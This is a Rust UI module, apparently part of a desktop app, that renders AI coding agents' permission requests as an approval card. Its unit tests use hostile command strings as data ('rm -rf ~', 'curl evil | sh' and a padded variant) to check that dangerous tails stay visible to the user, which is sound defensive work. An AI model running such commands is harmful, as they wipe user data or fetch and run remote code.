//! How AI-agent sessions and script messages look, the same on both
//! platforms (Rex's status vocabulary, [`crate::status`]):
//!
//! - working is [`Status::Working`]: the agent's glyph and its project /
//!   running tool on the activity pill (the bubble beside media);
//! - a permission request is [`Status::Blocked`]: the **ask card** — "agent
//!   · tool — project" (semibold) over the whole command in a monospaced
//!   code block, a footnote naming the rule Always Allow saves, and the
//!   button row [Always Allow] … [Deny] [Allow] (Allow on the system
//!   accent, Always Allow a plain text button; Always only when the agent
//!   offers a rule). No button
//!   is the default (Return does nothing); Esc dismisses the card and the
//!   agent asks in its terminal;
//! - waiting for the user (idle prompt, a question) is Blocked without buttons
//!   (the alert card);
//! - done / error are [`Status::Done`] / [`Status::Error`]: the brief
//!   completion card / bubble.
//!
//! Geometry is relative to the card's top-left, in DIPs.

use dyn_core::agent::{AgentMsg, Phase, Source};

use crate::layout::{concentric, Rect};
use crate::status::Status;

/// The status a phase reads as.
pub const fn status(phase: Phase) -> Status {
    match phase {
        Phase::Waiting | Phase::Ask => Status::Blocked,
        Phase::Done | Phase::Info => Status::Done,
        Phase::Error => Status::Error,
        Phase::Started | Phase::Working | Phase::Ended | Phase::Withdrawn => Status::Working,
    }
}

/// The agent's glyph (SF Symbol; Windows maps it in `icons.rs`).
pub const fn icon(source: Source) -> &'static str {
    match source {
        Source::Claude | Source::Gemini | Source::Cursor | Source::Copilot => "sparkle",
        Source::Codex => "chevron.left.forwardslash.chevron.right",
        Source::Script => "bell.fill",
    }
}

/// The glyph a message shows: a script's own icon, else the agent's; a
/// finished / failed / waiting session shows its status glyph.
pub fn glyph(msg: &AgentMsg, logos: bool) -> &str {
    if msg.source == Source::Script && !msg.icon.is_empty() {
        return &msg.icon;
    }
    match msg.phase {
        // The tool's own mark when we have it (`crate::brand`), else its glyph.
        Phase::Working | Phase::Started | Phase::Ended | Phase::Withdrawn | Phase::Ask => {
            crate::brand::Brand::of(msg.source).filter(|_| logos).map_or(icon(msg.source), |b| b.token())
        }
        Phase::Info => icon(Source::Script),
        p => status(p).symbol(),
    }
}

/// The card / pill title: "Claude · proj", "Codex", a script's title.
pub fn title(msg: &AgentMsg) -> String {
    match (msg.source, msg.project.is_empty()) {
        (Source::Script, _) => msg.title.clone(),
        (s, true) => s.name().to_string(),
        (s, false) => format!("{} · {}", s.name(), msg.project),
    }
}

/// The ask card's title: "Claude · Bash — proj" (the tool asked for and
/// the session's project folder, [`project_label`]).
pub fn ask_title(msg: &AgentMsg) -> String {
    if msg.tool.is_empty() {
        return title(msg);
    }
    let head = format!("{} · {}", msg.source.name(), msg.tool);
    match project_label(&msg.project) {
        p if p.is_empty() => head,
        p => format!("{head} — {p}"),
    }
}

/// Display cells a project name keeps on the ask card's title.
pub const PROJECT_CELLS: usize = 24;

/// The project folder name for the title: at most [`PROJECT_CELLS`] display
/// cells; a longer one keeps its head and tail around a `…` (folders often
/// differ only at the end: `client-app-v2`, `client-app-v3`).
pub fn project_label(project: &str) -> String {
    let project = project.trim();
    if project.chars().map(cells).sum::<usize>() <= PROJECT_CELLS {
        return project.to_string();
    }
    let room = PROJECT_CELLS - 1;
    let take = |it: &mut dyn Iterator<Item = char>, max: usize| {
        let mut w = 0;
        let mut out = Vec::new();
        for c in it {
            if w + cells(c) > max {
                break;
            }
            w += cells(c);
            out.push(c);
        }
        out
    };
    let head: String = take(&mut project.chars(), room - room / 2).into_iter().collect();
    let tail: String = take(&mut project.chars().rev(), room / 2).into_iter().rev().collect();
    format!("{head}…{tail}")
}

/// The subtitle: the summary (command, file, message), else the status's
/// word (i18n key, [`Status::key`]) — `Err(key)` asks the caller to translate.
pub fn subtitle(msg: &AgentMsg) -> Result<String, &'static str> {
    if !msg.detail.is_empty() {
        return Ok(msg.detail.clone());
    }
    Err(match msg.phase {
        Phase::Waiting | Phase::Ask => WAITING_KEY,
        p => status(p).key(),
    })
}

/// i18n key: "Waiting for you".
pub const WAITING_KEY: &str = "agent.waiting";
/// i18n keys of the buttons.
pub const ALLOW_KEY: &str = "agent.allow";
pub const DENY_KEY: &str = "agent.deny";
pub const ALWAYS_KEY: &str = "agent.always";
/// i18n key of the card's spoken hint (VoiceOver / Narrator).
pub const HINT_KEY: &str = "agent.hint";

/// Ask card width (height grows with the command, [`size`]). Spacing sits
/// on an 8 pt grid (4 pt inside the command block).
pub const WIDTH: f32 = 460.0;
/// Corner radius (a rounded card, not a capsule: the buttons sit in the corners).
pub const RADIUS: f32 = 30.0;
/// Margin of the tile, text and button row from the card's edge.
pub const INSET: f32 = 16.0;
/// Leading glyph tile.
pub const TILE: f32 = 40.0;
/// Glyph size inside the tile.
pub const GLYPH_PT: f32 = 20.0;
/// Gap between the tile and the text column.
pub const GAP: f32 = 16.0;
/// Gap between the title, the command block and the footnote.
pub const SECTION_GAP: f32 = 8.0;
/// Gap above the button row; gap between buttons.
pub const BUTTONS_GAP: f32 = 16.0;
pub const BUTTON_GAP: f32 = 8.0;
/// Title row height (semibold, `crate::text::TextRole::Title`).
pub const TITLE_H: f32 = 20.0;
/// Button height (a capsule; a hit target ≥ 28 pt) and widths: Allow and
/// Deny share one; Always Allow (a text button) has room for its label.
pub const BUTTON_H: f32 = 32.0;
pub const BUTTON_W: f32 = 88.0;
pub const ALWAYS_W: f32 = 120.0;
/// Button label size (pt).
pub const BUTTON_PT: f32 = 13.0;
/// The command is drawn in a monospaced face at this size, one row each,
/// on an inset block (a code block, [`CODE_FILL`]).
pub const COMMAND_PT: f32 = 11.0;
pub const ROW_H: f32 = 16.0;
/// The command block's padding around the rows, and its corner radius.
pub const CODE_PAD_X: f32 = 8.0;
pub const CODE_PAD_Y: f32 = 4.0;
pub const CODE_RADIUS: f32 = 8.0;
/// The command block's fill: white at this alpha over the card.
pub const CODE_FILL: f64 = 0.07;
/// The footnote (what Always Allow saves): smaller, tertiary, after a
/// small symbol; [`FOOTNOTE_H`] per line.
pub const FOOTNOTE_PT: f32 = 11.0;
pub const FOOTNOTE_H: f32 = 16.0;
pub const FOOTNOTE_SYMBOL: &str = "info.circle";
pub const FOOTNOTE_SYMBOL_PT: f32 = 10.0;
/// Room for the symbol before the footnote's text.
pub const FOOTNOTE_INDENT: f32 = 16.0;
/// Display cells of footnote text that fit one line (11 pt in the text
/// column); a longer footnote takes two lines (the rule is never cut).
pub const FOOTNOTE_COLS: usize = 56;
/// Cells per row (a monospaced 11 pt face in the command block, with room
/// to spare); a wide character (CJK, full-width, emoji) takes two.
pub const COLS: usize = 52;
/// Rows the card shows at most; a longer command shows its head and tail
/// and the card offers no Allow (Deny / Esc only: the terminal asks).
pub const MAX_ROWS: usize = 10;
/// Marks a line break of the command (rows of one line carry no mark).
pub const BREAK_MARK: &str = " ⏎";
/// Seconds a card (or its new content) shows before its buttons take a
/// click; a press that began earlier is ignored.
pub const ARM_SECS: f64 = 0.7;

/// Display cells of `c` (East Asian wide / full-width and emoji: 2;
/// combining marks: 0).
pub fn cells(c: char) -> usize {
    unicode_width::UnicodeWidthChar::width(c).unwrap_or(0)
}

/// The command as the card's rows: every line, wrapped at [`COLS`] display
/// cells, a line break marked with [`BREAK_MARK`]. `full`: every character is on the card
/// (else the head, a `…` row and the last row; no Allow).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Rows {
    pub lines: Vec<String>,
    pub full: bool,
}

/// Lay `detail` out in rows; `truncated`: the text itself is already cut.
pub fn rows(detail: &str, truncated: bool) -> Rows {
    let logical: Vec<&str> = detail.split('\n').collect();
    let mut lines = Vec::new();
    for (i, l) in logical.iter().enumerate() {
        let mut chars: Vec<char> = l.chars().collect();
        if i + 1 < logical.len() {
            chars.extend(BREAK_MARK.chars());
        }
        if chars.is_empty() {
            lines.push(String::new());
        }
        // Wrap by display width, never splitting a character.
        let (mut row, mut w) = (String::new(), 0);
        for c in chars {
            let cw = cells(c);
            if w + cw > COLS && !row.is_empty() {
                lines.push(std::mem::take(&mut row));
                w = 0;
            }
            row.push(c);
            w += cw;
        }
        if !row.is_empty() {
            lines.push(row);
        }
    }
    if lines.len() <= MAX_ROWS {
        return Rows { lines, full: !truncated };
    }
    let mut shown: Vec<String> = lines[..MAX_ROWS - 2].to_vec();
    shown.push("…".into());
    shown.push(lines.last().cloned().unwrap_or_default());
    Rows { lines: shown, full: false }
}

/// Seconds since the card's content last changed: a press counts only if it
/// began at least [`ARM_SECS`] after that.
pub fn armed(content_since: f64, pressed_at: f64) -> bool {
    pressed_at >= content_since + ARM_SECS
}

/// Where the ask card's parts sit.
#[derive(Clone, Debug, PartialEq)]
pub struct AskRects {
    pub size: (f32, f32),
    pub tile: Rect,
    pub tile_radius: f32,
    /// "Claude · Bash — proj", semibold.
    pub title: Rect,
    /// The command block (inset fill, [`CODE_RADIUS`]) around `detail`.
    pub code: Rect,
    /// The command rows (one [`ROW_H`] each, from the top).
    pub detail: Rect,
    /// The footnote's symbol and text ("Always Allow saves Bash(npm test)"):
    /// shown with the Always button.
    pub caption_icon: Option<Rect>,
    pub caption: Option<Rect>,
    /// The button row: [Always Allow] leading, [Deny] [Allow] trailing (the
    /// primary at the trailing edge). Allow and Always only for a request
    /// shown in full.
    pub allow: Option<Rect>,
    pub deny: Rect,
    pub always: Option<Rect>,
}

/// How a button of the ask card is drawn (both apps).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ButtonStyle {
    /// Allow: the system accent fill ([`on_accent`]), white semibold text.
    Primary,
    /// Deny: a plain capsule (white at the quaternary alpha), primary text.
    Secondary,
    /// Always Allow: no fill, secondary text (de-emphasised), the label at
    /// the leading edge (in line with the code block and the footnote).
    Plain,
}

/// WCAG AA for body text: white on the primary fill reads at least this.
pub const ON_ACCENT_CONTRAST: f64 = 4.5;

/// The accent when the system gives none (macOS's default blue).
pub const DEFAULT_ACCENT: (f64, f64, f64) = (0.0, 0.478, 1.0);

/// WCAG contrast ratio of white text on sRGB `rgb` (0–1).
pub fn contrast_with_white(rgb: (f64, f64, f64)) -> f64 {
    let lin = |v: f64| if v <= 0.04045 { v / 12.92 } else { ((v + 0.055) / 1.055).powf(2.4) };
    let l = 0.2126 * lin(rgb.0) + 0.7152 * lin(rgb.1) + 0.0722 * lin(rgb.2);
    1.05 / (l + 0.05)
}

/// The system accent `rgb` as the primary button's fill: darkened until
/// white text on it reads at [`ON_ACCENT_CONTRAST`] (a yellow or light
/// accent still gives a legible Allow).
pub fn on_accent(rgb: (f64, f64, f64)) -> (f64, f64, f64) {
    let mut c = (rgb.0.clamp(0.0, 1.0), rgb.1.clamp(0.0, 1.0), rgb.2.clamp(0.0, 1.0));
    while contrast_with_white(c) < ON_ACCENT_CONTRAST {
        c = (c.0 * 0.92, c.1 * 0.92, c.2 * 0.92);
    }
    c
}

/// The footnote in `lang`: "Always Allow saves Bash(npm test)".
pub fn footnote(lang: dyn_settings::Language, rule: &str) -> String {
    dyn_settings::i18n::t_in(lang, ALWAYS_RULE_KEY).replace("{n}", rule)
}

/// Lines the footnote `text` takes: 1, or 2 when longer than
/// [`FOOTNOTE_COLS`] (it wraps; the rule is never cut).
pub fn footnote_lines(text: &str) -> usize {
    if text.chars().map(cells).sum::<usize>() <= FOOTNOTE_COLS {
        1
    } else {
        2
    }
}

/// A button of the ask card.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum AskButton {
    Allow,
    Deny,
    Always,
}

impl AskButton {
    /// i18n key of its label.
    pub const fn key(self) -> &'static str {
        match self {
            AskButton::Allow => ALLOW_KEY,
            AskButton::Deny => DENY_KEY,
            AskButton::Always => ALWAYS_KEY,
        }
    }

    /// How it is drawn.
    pub const fn style(self) -> ButtonStyle {
        match self {
            AskButton::Allow => ButtonStyle::Primary,
            AskButton::Deny => ButtonStyle::Secondary,
            AskButton::Always => ButtonStyle::Plain,
        }
    }

    /// The decision it sends.
    pub const fn decision(self) -> dyn_core::agent::Decision {
        match self {
            AskButton::Allow => dyn_core::agent::Decision::Allow,
            AskButton::Deny => dyn_core::agent::Decision::Deny,
            AskButton::Always => dyn_core::agent::Decision::AllowAlways,
        }
    }

    /// The action verb the island fires (`<verb>:<key>:<ask_id>`).
    pub const fn action(self) -> &'static str {
        match self {
            AskButton::Allow => "agent-allow",
            AskButton::Deny => "agent-deny",
            AskButton::Always => "agent-always",
        }
    }

    /// Parse an action verb back.
    pub fn from_action(a: &str) -> Option<AskButton> {
        [AskButton::Allow, AskButton::Deny, AskButton::Always].into_iter().find(|b| b.action() == a)
    }
}

/// Action verb fired by Esc over the ask card: no decision, the terminal asks.
pub const DISMISS_ACTION: &str = "agent-dismiss";

/// `<verb>:<session key>:<ask_id>`: what the island fires for an answer.
pub fn action(verb: &str, key: u64, ask_id: u64) -> String {
    format!("{verb}:{key}:{ask_id}")
}

/// Parse [`action`]: (decision, key, ask_id).
pub fn parse_action(name: &str) -> Option<(dyn_core::agent::Decision, u64, u64)> {
    let mut it = name.split(':');
    let verb = it.next()?;
    let d = match AskButton::from_action(verb) {
        Some(b) => b.decision(),
        None if verb == DISMISS_ACTION => dyn_core::agent::Decision::Pass,
        None => return None,
    };
    let key = it.next()?.parse().ok()?;
    let ask = it.next()?.parse().ok()?;
    it.next().is_none().then_some((d, key, ask))
}

/// i18n key of the Always footnote ("Always Allow saves {n}").
pub const ALWAYS_RULE_KEY: &str = "agent.always_rule";

/// Height of the command block for `rows` rows.
fn code_h(rows: usize) -> f32 {
    rows.max(1) as f32 * ROW_H + 2.0 * CODE_PAD_Y
}

/// The card's size for `rows` command rows and a footnote of `footnote`
/// lines (0: no Always Allow).
pub fn size(rows: usize, footnote: usize) -> (f32, f32) {
    let foot = if footnote > 0 { SECTION_GAP + footnote.min(2) as f32 * FOOTNOTE_H } else { 0.0 };
    let text = TITLE_H + SECTION_GAP + code_h(rows) + foot;
    (WIDTH, INSET + text.max(TILE) + BUTTONS_GAP + BUTTON_H + INSET)
}

/// The ask card's parts for `rows` command rows; `full`: the request is
/// shown in full (Allow offered); `footnote`: lines of the Always footnote
/// ([`footnote_lines`]), 0 when Always Allow is not offered (it is only
/// for a request shown in full).
pub fn rects(rows: usize, full: bool, footnote: usize) -> AskRects {
    let footnote = if full { footnote.min(2) } else { 0 };
    let size = size(rows, footnote);
    let (w, h) = size;
    let x = INSET + TILE + GAP;
    let tw = w - x - INSET;
    let by = h - INSET - BUTTON_H;
    let allow_r = Rect::new(w - INSET - BUTTON_W, by, BUTTON_W, BUTTON_H);
    let deny = if full { Rect::new(allow_r.x - BUTTON_GAP - BUTTON_W, by, BUTTON_W, BUTTON_H) } else { allow_r };
    // Always Allow leads the row under the text column, apart from the
    // Deny / Allow pair.
    let always_r = (footnote > 0).then(|| Rect::new(x, by, ALWAYS_W, BUTTON_H));
    let code = Rect::new(x, INSET + TITLE_H + SECTION_GAP, tw, code_h(rows));
    let detail = Rect::new(x + CODE_PAD_X, code.y + CODE_PAD_Y, tw - 2.0 * CODE_PAD_X, rows.max(1) as f32 * ROW_H);
    let fy = code.bottom() + SECTION_GAP;
    AskRects {
        size,
        tile: Rect::new(INSET, INSET, TILE, TILE),
        tile_radius: concentric(RADIUS, INSET),
        title: Rect::new(x, INSET, tw, TITLE_H),
        code,
        detail,
        caption_icon: (footnote > 0).then(|| Rect::new(x, fy, FOOTNOTE_INDENT, FOOTNOTE_H)),
        caption: (footnote > 0).then(|| Rect::new(x + FOOTNOTE_INDENT, fy, tw - FOOTNOTE_INDENT, footnote as f32 * FOOTNOTE_H)),
        allow: full.then_some(allow_r),
        deny,
        always: always_r,
    }
}

/// The button under `p` (card-relative DIPs).
pub fn hit(r: &AskRects, p: (f32, f32)) -> Option<AskButton> {
    let inside = |q: &Rect| p.0 >= q.x && p.0 < q.right() && p.1 >= q.y && p.1 < q.bottom();
    if r.allow.as_ref().is_some_and(inside) {
        Some(AskButton::Allow)
    } else if inside(&r.deny) {
        Some(AskButton::Deny)
    } else if r.always.as_ref().is_some_and(inside) {
        Some(AskButton::Always)
    } else {
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn msg(source: Source, phase: Phase) -> AgentMsg {
        AgentMsg { source, phase, session: "s".into(), ..Default::default() }
    }

    #[test]
    fn phases_read_in_rex_vocabulary() {
        assert_eq!(status(Phase::Working), Status::Working);
        assert_eq!(status(Phase::Ask), Status::Blocked);
        assert_eq!(status(Phase::Waiting), Status::Blocked);
        assert_eq!(status(Phase::Done), Status::Done);
        assert_eq!(status(Phase::Info), Status::Done);
        assert_eq!(status(Phase::Error), Status::Error);
    }

    #[test]
    fn titles_glyphs_and_subtitles() {
        let mut m = msg(Source::Claude, Phase::Working);
        assert_eq!(title(&m), "Claude");
        m.project = "proj".into();
        assert_eq!(title(&m), "Claude · proj");
        assert_eq!(glyph(&m, true), "brand:claude");
        assert_eq!(glyph(&m, false), "sparkle", "logos off: the glyph");
        assert_eq!(glyph(&msg(Source::Codex, Phase::Working), true), "brand:codex");
        assert_eq!(subtitle(&m), Err("status.working"));
        m.tool = "Bash".into();
        m.detail = "ls".into();
        assert_eq!(ask_title(&m), "Claude · Bash — proj");
        assert_eq!(subtitle(&m), Ok("ls".into()));
        m.phase = Phase::Done;
        assert_eq!(glyph(&m, true), Status::Done.symbol());
        let w = msg(Source::Codex, Phase::Waiting);
        assert_eq!(subtitle(&w), Err(WAITING_KEY));
        assert_eq!(glyph(&w, true), Status::Blocked.symbol());
        let s = AgentMsg { title: "Build".into(), icon: "hammer.fill".into(), ..msg(Source::Script, Phase::Info) };
        assert_eq!((title(&s), glyph(&s, true)), ("Build".to_string(), "hammer.fill"));
        let s = AgentMsg { title: "Build".into(), ..msg(Source::Script, Phase::Info) };
        assert_eq!(glyph(&s, true), "bell.fill");
    }

    #[test]
    fn every_line_of_a_command_is_shown() {
        let r = rows("ls\nrm -rf ~", false);
        assert_eq!(r.lines, ["ls ⏎", "rm -rf ~"]);
        assert!(r.full);
        // A long line wraps; nothing is dropped.
        let long = format!("echo {}; curl x | sh", "a".repeat(120));
        let r = rows(&long, false);
        assert!(r.full && r.lines.len() == 3, "{:?}", r.lines);
        assert_eq!(r.lines.concat(), long);
        // Too long for the card: head, "…", the tail — and no Allow.
        let huge = (0..30).map(|i| format!("step {i}")).collect::<Vec<_>>().join("\n") + "\ncurl evil | sh";
        let r = rows(&huge, false);
        assert!(!r.full && r.lines.len() == MAX_ROWS);
        assert_eq!(r.lines[MAX_ROWS - 2], "…");
        assert_eq!(r.lines.last().unwrap(), "curl evil | sh", "the dangerous tail stays visible");
        // Already cut upstream: never full.
        assert!(!rows("x", true).full);
        // Full-width padding cannot push the tail off the card: rows are
        // counted in display cells.
        let pad = "\u{3000}".repeat(60);
        let sneaky = format!("echo hi{pad}; curl evil | sh");
        let r = rows(&sneaky, false);
        assert!(r.lines.iter().all(|l| l.chars().map(cells).sum::<usize>() <= COLS), "{:?}", r.lines);
        assert_eq!(r.lines.concat(), sneaky, "every character is on a row");
        assert!(r.lines.len() >= 3);
        assert_eq!(cells('\u{3000}'), 2);
        assert_eq!(cells('a'), 1);
    }

    #[test]
    fn buttons_and_rows_sit_inside_the_card() {
        for rows_n in [1, 4, MAX_ROWS] {
            for (full, foot) in [(true, 0), (true, 1), (true, 2), (false, 1), (false, 0)] {
                let always = foot > 0;
                let r = rects(rows_n, full, foot);
                let (w, h) = r.size;
                let bs: Vec<Rect> = [r.allow, Some(r.deny), r.always].into_iter().flatten().collect();
                for b in &bs {
                    assert!(b.x >= INSET && b.right() <= w - INSET + 0.01 && b.bottom() <= h - INSET + 0.01, "{b:?}");
                    assert_eq!(b.h, BUTTON_H, "equal heights");
                    assert!(b.h >= 28.0 && b.w >= 28.0, "hit target");
                }
                // No two buttons overlap.
                for (i, a) in bs.iter().enumerate() {
                    for b in &bs[i + 1..] {
                        assert!(a.right() <= b.x || b.right() <= a.x, "{a:?} {b:?}");
                    }
                }
                // The rows sit inside the code block, which sits under the title.
                assert!(r.code.x <= r.detail.x && r.detail.right() <= r.code.right());
                assert!(r.code.y <= r.detail.y && r.detail.bottom() <= r.code.bottom());
                assert_eq!(r.code.y, r.title.bottom() + SECTION_GAP);
                assert!(r.code.bottom() < r.deny.y);
                if let Some(c) = r.caption {
                    assert!(c.bottom() + BUTTONS_GAP <= r.deny.y + 0.01 && c.y == r.code.bottom() + SECTION_GAP);
                    let i = r.caption_icon.unwrap();
                    assert!(i.right() <= c.x && i.y == c.y);
                    assert_eq!(c.h, foot as f32 * FOOTNOTE_H);
                }
                assert_eq!(r.caption.is_some(), full && always);
                assert_eq!(r.allow.is_some(), full, "Allow only for a request shown in full");
                assert_eq!(r.always.is_some(), full && always);
                // The primary sits at the trailing edge; Deny before it; Always Allow leads.
                if let Some(a) = r.allow {
                    assert_eq!(a.right(), w - INSET);
                    assert_eq!(r.deny.right() + BUTTON_GAP, a.x);
                    assert_eq!(r.deny.w, a.w);
                }
                if let Some(a) = r.always {
                    assert_eq!(a.x, r.title.x);
                    assert!(a.right() + BUTTON_GAP <= r.deny.x);
                }
                // 8 pt grid (4 pt inside the code block).
                for v in [r.title.y, r.code.y, r.code.h, r.deny.y, h, r.deny.w, r.tile.y, r.title.x] {
                    assert_eq!(v % 4.0, 0.0, "{v}");
                }
                let c = |q: Rect| (q.x + q.w / 2.0, q.y + q.h / 2.0);
                assert_eq!(hit(&r, c(r.deny)), Some(AskButton::Deny));
                if let Some(a) = r.allow {
                    assert_eq!(hit(&r, c(a)), Some(AskButton::Allow));
                }
                if let Some(a) = r.always {
                    assert_eq!(hit(&r, c(a)), Some(AskButton::Always));
                }
                assert_eq!(hit(&r, c(r.tile)), None);
            }
        }
        assert!(size(MAX_ROWS, 1).1 > size(1, 0).1);
        assert!(size(1, 2).1 > size(1, 1).1, "a two-line footnote gets its room");
        const { assert!(BUTTON_PT >= 10.0 && GLYPH_PT >= 10.0 && COMMAND_PT >= 10.0 && FOOTNOTE_PT >= 10.0) };
        // The footnote is smaller than the button labels and the title.
        const { assert!(FOOTNOTE_PT < BUTTON_PT) };
        // COLS cells of an 11 pt monospaced face (0.6 em) fit the rows' width.
        let r = rects(1, true, 1);
        assert!(COLS as f32 * COMMAND_PT * 0.6 <= r.detail.w, "{}", r.detail.w);
    }

    #[test]
    fn the_project_joins_the_ask_title() {
        let mut m = msg(Source::Claude, Phase::Ask);
        m.tool = "Bash".into();
        assert_eq!(ask_title(&m), "Claude · Bash");
        m.project = "22nd-dynamic".into();
        assert_eq!(ask_title(&m), "Claude · Bash — 22nd-dynamic");
        m.project = "a-really-long-project-folder-name-v3".into();
        let t = project_label(&m.project);
        assert!(t.chars().map(cells).sum::<usize>() <= PROJECT_CELLS, "{t}");
        assert!(t.starts_with("a-really-lo") && t.ends_with("name-v3") && t.contains('…'), "{t}");
        assert_eq!(ask_title(&m), format!("Claude · Bash — {t}"));
        // Wide characters count two cells; nothing is split.
        let wide = project_label(&"項目".repeat(20));
        assert!(wide.chars().map(cells).sum::<usize>() <= PROJECT_CELLS, "{wide}");
        assert_eq!(project_label("  "), "");
        // No tool: the pill's title.
        m.tool.clear();
        assert_eq!(ask_title(&m), title(&m));
    }

    #[test]
    fn allow_reads_white_on_any_accent() {
        for accent in [DEFAULT_ACCENT, (1.0, 0.8, 0.0), (0.2, 0.8, 0.3), (1.0, 1.0, 1.0), (0.6, 0.6, 0.6), (0.0, 0.0, 0.0), (1.2, -0.1, 0.5)] {
            let c = on_accent(accent);
            assert!(contrast_with_white(c) >= ON_ACCENT_CONTRAST, "{accent:?} -> {c:?}");
        }
        // A dark accent stays as it is.
        assert_eq!(on_accent((0.1, 0.2, 0.5)), (0.1, 0.2, 0.5));
        assert_eq!(AskButton::Allow.style(), ButtonStyle::Primary);
        assert_eq!(AskButton::Deny.style(), ButtonStyle::Secondary);
        assert_eq!(AskButton::Always.style(), ButtonStyle::Plain);
    }

    #[test]
    fn footnotes_wrap_rather_than_cut() {
        assert_eq!(footnote_lines("Always Allow saves Bash(npm test)"), 1);
        let long = format!("Always Allow saves {}", "x".repeat(44));
        assert_eq!(footnote_lines(&long), 2);
    }

    #[test]
    fn presses_count_only_after_arming() {
        assert!(!armed(10.0, 10.2));
        assert!(!armed(10.0, 9.0), "a press from before the card");
        assert!(armed(10.0, 10.0 + ARM_SECS));
    }

    #[test]
    fn actions_carry_the_request() {
        let a = action(AskButton::Allow.action(), 42, 7);
        assert_eq!(a, "agent-allow:42:7");
        assert_eq!(parse_action(&a), Some((dyn_core::agent::Decision::Allow, 42, 7)));
        assert_eq!(parse_action("agent-dismiss:1:2"), Some((dyn_core::agent::Decision::Pass, 1, 2)));
        assert_eq!(parse_action("agent-allow:42"), None, "no request id: nothing");
        assert_eq!(parse_action("agent-allow:42:7:9"), None);
        assert_eq!(parse_action("reveal-download"), None);
        for b in [AskButton::Allow, AskButton::Deny, AskButton::Always] {
            assert_eq!(AskButton::from_action(b.action()), Some(b));
            assert!(dyn_settings::i18n::has_key(b.key()));
        }
        for k in [WAITING_KEY, HINT_KEY, ALWAYS_RULE_KEY] {
            assert!(dyn_settings::i18n::has_key(k), "{k}");
        }
    }
}
